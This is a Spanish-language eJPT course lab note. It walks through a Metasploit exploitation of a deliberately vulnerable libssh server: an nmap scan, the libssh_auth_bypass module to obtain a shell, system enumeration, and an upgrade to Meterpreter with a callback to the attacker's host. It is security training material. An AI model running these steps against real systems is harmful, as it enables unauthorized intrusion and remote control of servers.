---
title: "SSH - Explotación con MSF"
aliases:
  - "SSH - MSF Exploit"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/metasploit
  - tipo/lab
lang: es
---

# 🔬 SSH - Explotación con MSF

[Inicio](../../../README.md) › [eJPT](../../README.md) › [2. Pentesting de Host y Red](../README.md) › [The Metasploit Framework](../3-metasploit.md)

## Lab 1

> [!example] 🔬 [Vulnerable SSH server](https://www.attackdefense.com/challengedetails?cid=448)
> - IP objetivo: `192.66.211.3`
> - Explotar el objetivo con el módulo adecuado de Metasploit Framework
> - [libssh Exploitdb](https://www.exploit-db.com/search?q=libssh)
> - [libssh Authentication Bypass Scanner](https://www.rapid7.com/db/modules/auxiliary/scanner/ssh/libssh_auth_bypass/)

```bash
ip -br -c a
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 192.66.211.3
setg RHOST 192.66.211.3
workspace -a libssh
```

- Realizar un escaneo con `nmap` directamente dentro de MSF

```bash
db_nmap -sS -sV -O 192.66.211.3
```

![db_nmap -sS -sV -O 192.66.211.3](assets/image-20230416142245546.png)

```bash
search libssh_auth_bypass
use auxiliary/scanner/ssh/libssh_auth_bypass
info
# Description:
#   This module exploits an authentication bypass in libssh server code 
#   where a USERAUTH_SUCCESS message is sent in place of the expected 
#   USERAUTH_REQUEST message. libssh versions 0.6.0 through 0.7.5 and 
#   0.8.0 through 0.8.3 are vulnerable. Note that this module's success 
#   depends on whether the server code can trigger the correct 
#   (shell/exec) callbacks despite only the state machine's 
#   authenticated state being set. Therefore, you may or may not get a 
#   shell if the server requires additional code paths to be followed.
options
set SPAWN_PTY true
run
sessions
sessions 3
```

![Metasploit - auxiliary/scanner/ssh/libssh_auth_bypass](assets/image-20230416142702051.png)

- Enumerar información del sistema

```bash
id
cat /etc/*release
uname -r
```

![](assets/image-20230416142810774.png)

- Post-explotación: escalar de shell a `Meterpreter`

```bash
background # or CTRL+Z
search shell_to_meterpreter
use post/multi/manage/shell_to_meterpreter
set SESSION 3
set LHOST eth1
run

sessions
sessions 4
```

![shell_to_meterpreter](assets/image-20230416142923675.png)

------
